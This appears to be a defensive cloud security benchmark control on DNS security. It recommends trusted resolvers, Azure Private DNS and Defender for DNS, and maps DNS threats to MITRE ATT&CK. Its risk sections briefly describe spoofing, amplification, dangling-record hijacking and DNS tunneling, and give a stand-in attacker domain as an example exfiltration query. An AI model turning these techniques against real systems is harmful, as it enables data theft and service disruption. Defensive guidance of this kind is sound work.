## NS-10: Ensure Domain Name System (DNS) security

### Security principle

Ensure that Domain Name System (DNS) security configuration protects against known risks:

- Use trusted authoritative and recursive DNS services across your cloud environment to ensure the client (such as operating systems and applications) receives the correct resolution result.
- Separate the public and private DNS resolution so the DNS resolution process for the private network can be isolated from the public network.
- Ensure your DNS security strategy also includes mitigations against common attacks, such as dangling DNS, DNS amplifications attacks, DNS poisoning and spoofing, and so on.

### Risk to mitigate

Threat actors attack DNS services or exploit vulnerable DNS services to compromise applications and redirect traffic.

- **DNS spoofing/poisoning:** Adversaries forge DNS responses or corrupt resolver caches (e.g., Kaminsky attack) to redirect clients to malicious servers, enabling phishing or data interception.
- **DNS amplification attacks:** Attackers exploit misconfigured DNS servers to amplify DDoS traffic (e.g., 60-byte query yielding 4,000-byte response), overwhelming target networks.
- **Dangling DNS exploitation:** Dangling records (e.g., stale CNAMEs) allow adversaries to hijack decommissioned resources, redirecting traffic to malicious endpoints for phishing or malware.
- **Data exfiltration via DNS tunneling:** Malicious actors encode data in DNS queries (e.g., data.exfil.evil.com) to covertly exfiltrate sensitive information, bypassing firewalls.
- **Phishing/malware delivery:** Compromised resolvers redirect legitimate domains to attacker-controlled IPs, delivering phishing pages or malware to unsuspecting clients.

### MITRE ATT&CK

- **Command and Control (TA0011):** Use DNS tunneling to encode C2 commands in queries (e.g., data.exfil.evil.com) or spoof resolutions to connect to malicious servers (e.g., T1071.004 - Application Layer Protocol: DNS).
- **Collection (TA0009):** Collect data by spoofing DNS to redirect users to phishing sites or exfiltrating data via tunneling (e.g., T1040 - Network Sniffing).
- **Impact (TA0040):** DNS amplification attacks, sending small queries to generate large responses, disrupting service availability (e.g., T1498.002 - Network Denial of Service: Reflection Amplification).
- **Initial Access (TA0001):** Exploit dangling DNS records or spoofed resolutions to deliver malware/phishing, gaining entry to systems (e.g., T1190 - Exploit Public-Facing Application).

### NS-10.1: Use trusted DNS service

Use trusted DNS services to ensure clients receive correct resolution results and protect against DNS-based attacks. Azure provides the recursive DNS service at 168.63.129.16 (typically assigned via DHCP or preconfigured) for workload DNS resolution at the operating system or application level. Alternatively, use trusted external DNS servers. For organizations hosting their own domains, Azure DNS provides reliable authoritative DNS hosting. Organizations building custom DNS servers should follow NIST SP 800-81 Rev. 3 secure deployment guidelines:

- **Use Azure recursive DNS or trusted external DNS:** Configure workloads to use Azure recursive DNS (168.63.129.16) or trusted external DNS servers in VM operating systems or application DNS settings to ensure reliable name resolution.
- **Allow Azure DNS in firewall rules:** Add 168.63.129.16 to firewall and NSG allow lists to ensure proper DNS functionality for Azure resources.
- **Host domains on Azure DNS:** Use Azure DNS to host domain resolution for authoritative DNS needs, providing reliable and scalable DNS hosting (note: Azure DNS does not provide domain registration service).
- **Follow secure DNS deployment guidelines:** If building custom DNS servers, follow NIST SP 800-81 Rev. 3 Secure Domain Name System (DNS) Deployment Guide to implement security best practices.

### NS-10.2: Use Private DNS in virtual network

Use Azure Private DNS to establish private DNS zones where DNS resolution remains within the virtual network, preventing DNS queries from traversing public networks. This is essential for private endpoint configurations, where private DNS zones override public DNS resolution to route traffic privately to Azure services. Custom DNS solutions can further restrict resolution to only trusted sources, enhancing security for private workloads:

- **Deploy Azure Private DNS for private resolution:** Use Azure Private DNS to create private DNS zones that keep DNS resolution within the virtual network, ensuring queries never leave your network boundary.
- **Configure private DNS for private endpoints:** Configure private DNS zones for private endpoints to override public DNS resolution and ensure clients resolve private endpoint FQDNs to private IP addresses within the virtual network.
- **Implement custom DNS for restricted resolution:** Use custom DNS servers to restrict DNS resolution to only allow trusted resolution sources for your clients, providing additional control over name resolution security.

### NS-10.3: Use Defender for DNS for advanced protection

Use Microsoft Defender for DNS to detect and alert on advanced DNS-based security threats including data exfiltration via DNS tunneling, command-and-control communication, malicious domain interactions (phishing, crypto mining), and DNS attacks involving malicious resolvers. Defender for DNS protection is now included in Defender for Servers Plan. Additionally, use Microsoft Defender for App Service to detect dangling DNS records that could enable subdomain takeover attacks when decommissioning websites:

- **Enable Defender for DNS protection:** Use Microsoft Defender for DNS (included in Defender for Servers Plan) to monitor and alert on suspicious DNS activity including data exfiltration via DNS tunneling, malware command-and-control communication, and interactions with malicious domains.
- **Monitor for malicious DNS activity:** Configure alerts to detect communication with malicious DNS resolvers and DNS attacks that could compromise workload security or DNS service availability.
- **Detect dangling DNS records:** Use Microsoft Defender for App Service to identify dangling DNS records when decommissioning App Service websites, preventing subdomain takeover attacks by ensuring custom domains are removed from DNS registrars.

### Implementation example

**Challenge:** An enterprise needed comprehensive DNS security covering trusted resolution services, private network DNS for internal resources, and advanced threat detection across hybrid cloud infrastructure.

**Solution approach:**

- Deployed [Azure recursive DNS (168.63.129.16)](/en-us/azure/virtual-network/what-is-ip-address-168-63-129-16) for all Azure VM workloads with NSG rules allowing DNS traffic
- Hosted authoritative zones on [Azure DNS](/en-us/azure/dns/dns-overview) for public domain resolution with geo-distribution
- Implemented [Azure Private DNS zones](/en-us/azure/dns/private-dns-overview) for private endpoint resolution (privatelink.database.windows.net, privatelink.blob.core.windows.net) linked to production VNets
- Configured [Private DNS integration](/en-us/azure/private-link/private-endpoint-dns-integration) ensuring private endpoint FQDNs resolve to private IPs (e.g., sqlserver.database.windows.net → 10.0.2.4)
- Enabled [Microsoft Defender for DNS](/en-us/azure/defender-for-cloud/defender-for-dns-introduction) through Defender for Servers Plan to monitor DNS tunneling, C2 communication, and malicious domain interactions
- Deployed [Defender for App Service](/en-us/azure/defender-for-cloud/defender-for-app-service-introduction) to detect dangling DNS records during website decommissioning

**Outcome:** The DNS security implementation ensured reliable name resolution for cloud workloads while maintaining privacy for internal resources. Private DNS zones prevented sensitive queries from traversing public networks, while Defender for DNS provided visibility into DNS-based threats including data exfiltration attempts and command-and-control activity. The solution eliminated subdomain takeover risks through automated dangling DNS detection during resource lifecycle changes.

### Criticality level

Must have.

### Control mapping

- **NIST SP 800-53 Rev.5:** SC-7, SI-4, SI-4(4), SI-4(5)
- **PCI-DSS v4:** 11.5.1, 12.10.1
- **CIS Controls v8.1:** 8.5, 13.6, 13.8
- **NIST CSF v2.0:** DE.CM-01, DE.CM-04, DE.AE-02
- **ISO 27001:2022:** A.8.16, A.8.22, A.5.24
- **SOC 2:** CC6.1, CC7.2, CC7.3
